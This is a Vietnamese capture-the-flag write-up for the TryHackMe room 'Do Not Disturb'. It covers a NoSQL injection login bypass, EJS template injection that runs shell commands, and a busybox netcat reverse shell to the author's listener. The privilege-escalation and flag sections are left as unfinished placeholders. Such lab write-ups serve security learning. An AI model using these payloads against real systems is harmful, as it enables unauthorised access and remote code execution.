---
title: "Do Not Disturb"
date: 2026-12-17
draft: false
categories: ["TryHackMe"]
tags: ["boot2root", "tryhackme"]
series: ["TryHackMe"]
math: false
toc: true
description: "Đầu tiên mình recon mục tiêu bằng threader3000 và nmap, mình thường dùng threader3000 để quét nhanh các cổng đang mở trước rối sau đó dùng nmap để ..."
---
## 1. Challenge Info

| Field | Details |
| :--- | :--- |
| **Name** | `Do Not Disturb` |
| **Platform** | `TryHackMe` |
| **Category** | `Boot2Root` |
| **Room URL** | `https://tryhackme.com/room/hh-donotdisturb-84a45644` |
| **OS / Stack** | `Linux` |
| **Date Solved** | `17/12/2026` |

## 2. Room Overview / Goal

> Tóm tắt mục tiêu của room hoặc yêu cầu chính cần đạt được.

## 3. Enumeration / Recon

Đầu tiên mình recon mục tiêu bằng `threader3000` và `nmap`, mình thường dùng `threader3000` để quét nhanh các cổng đang mở trước rối sau đó dùng nmap để xem chi tiết từng dịch vụ.

![alt text](Solve/assets/image-0.png)

![alt text](Solve/assets/image.png)

Chỉ có 2 port đang mở là `22` và `80`, không có gì đạc biệt với port 22. Truy cập vào dịch vụ http xem thử là một form đăng nhập.

![alt text](Solve/assets/image-1.png)

Từ kết quả `nmap` trước đó ta biết ứng dụng đang chạy trên `node.js` với `express` - một kiến trúc hướng Javascript, đây là một dấu hiệu cho thấy một hệ thống NoSQL có thể tồn tại, và dù mình không chắc chắn nhưng cũng đáng để xem xét.

Trước tiên mình thử một vài thông tin đăng nhập cơ bản nhưng đều trả về kết quả thất bại, mình cũng đã thử sử dụng `sqlmap` nhưng cũng không cho kết quả gì, nên rất có khả năng, đây là một hệ thống `NoSQL`.

## 4. Exploitation

### 4.1. Bypass login via NoSQL injection

Mình thử chuyển hướng sang tấn công `NoSQL` với payload cơ bản cho `MongoDB`:

```
username[$ne]=1&password[$ne]=1
```

Giải thích nhanh về payload:

1. `$ne` là 1 toán tử truy vấn của `MongoDB` có nghĩa là khác.
2. `[$ne]` để đánh lừa parser khi phân tích các tham số dạng object lông nhau. Cụ thể ở đây khi server nhận chuỗi `username[$ne]=1&password[$ne]=1`, nếu không được kiểm tra đầu vào, nó có thể được parse thành:

```json
    "username": {"$ne": "1"},
    "password": {"$ne": "1"}
```

có nghĩa là chọn user có `username` khác 1 và `password` khác 1.

![alt text](Solve/assets/image-2.png)

Tài khoản đăng nhập đã hợp lệ, tuy nhiên có vẻ tài khoản của chúng ta không phải nhân viên nên không có quyền truy cập.

![alt text](Solve/assets/image-3.png)

Bây giờ mình mới để  ý tới chi tiết này, có vẻ có một tài khoản là `attendant`, vì vậy mình chỉnh sửa payload lại một chút:

```
username=attendant&password[$ne]=1
```

Bây giờ thì đã đăng nhập thành công và mình được chuyển hướng tới `/staff`.

## 4.2. Khai thác lỗ hổng SSTI - EJS

![alt text](Solve/assets/image-4.png)

Ứng dụng xác định nó đang sử dụng `EJS` - một template engine của node.js và vì vậy mình sẽ test thử `SSTI`. Có thể tham khảo payload  [tại đây](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/JavaScript.md)

```js
global.process.mainModule.require("child_process").execSync("id").toString()
```

```
Dear uid=996(poolside) gid=996(poolside) groups=996(poolside)
, your Byte Lotus cabana is confirmed.
```

Output hiển thị kết quả trả về của lệnh `id`, xác minh ứng dụng tồn tại `SSTI`.

## 4.3. User flag

```js
global.process.mainModule.require("child_process").execSync("busybox nc 192.168.165.100 4444 -e sh").toString()
```

Mình thực hiện lấy rev shell, và ở đây mình sử dụng tool `penelope` để lắng nghe kết nối.

![alt text](Solve/assets/image-5.png)

Thực hiện lấy shell thành công với quyền user `poolside`.

```bash
cat /home/poolside/user.txt
```

![alt text](Solve/assets/image-6.png)


## 5. Privilege Escalation

- Mục tiêu tiếp theo là leo quyền đọc đuọc flag của root.


## 6. Flags & Takeaways

- **User Flag:** `THM{...}`
- **Root Flag:** `THM{...}`
- **Bài học rút ra:** ...
